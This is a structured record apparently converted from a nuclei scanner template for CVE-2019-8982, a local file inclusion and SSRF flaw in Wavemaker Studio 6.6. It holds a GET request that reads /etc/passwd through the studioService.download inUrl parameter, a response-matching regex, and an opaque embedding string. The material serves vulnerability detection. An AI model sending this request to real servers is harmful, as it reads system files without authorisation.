# Slot: f8b156bceca77fc4
## Domain
security/nuclei/critical

## Invariant
Wavemaker Studio 6.6 - Local File Inclusion/Server-Side Request Forgery

## Context
tags: cve, cve2019, wavemaker, lfi, ssrf, edb, vkev, vuln
cwe: CWE-918
provenance: nuclei-templates/http/cves/2019/CVE-2019-8982.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/wavemaker/studioService.download?method=getContent&inUrl=file///etc/passwd']

## Gate
- regex part=body values=['root:.*:0:0:'] cond=or
- status part=body values=[200] cond=or

## Embedding
7uD39h3n/f79/An19wQHBvkJEQMQCQj38wb2BvrUFPT+ARb8BvT9+/IQ8fr49ggADPwI8PgRD/whDvcICAfXAAQU/ufx/+b+ABEVBwED+/jz9PnxAwUFFhsE7eUVA+4CIAn2f+z69PkRAOvxDwIKBfvdBfn7Bf8I9/kd/wIFDhISFPoK9gQI//r3FAH0/u/0BxHpBfPo+RHkCwoBCgzpBxPwCi/53e4YAP7v9Qn1/Af8Gv0O7Pn3DPrp+fgACev+8AANAwD0AeQfDgkJ4wb89/4G8AAQ+t378w4L+OsG4pL0/gD27v4D7AUZEfDWBPUY+fsM8PbqDA35LQoA7v8QBOMB/gMREhX++v3lB/gIBhAR/wUEDxH27f72+hEB/PcWAfryLPL5Gwn9/gj89QP/DAj9/wET9QsQDP/07fYI/aL/IxDw/QD14xHsB/T4AhcU9h/s/w5ACvEKCQoQBQERIAgNAQcD9vX0B/MQ+OYM8gX4BwUK/xQgDOgJGw/5DQr3

## Metadata
- source: marked
- severity: critical
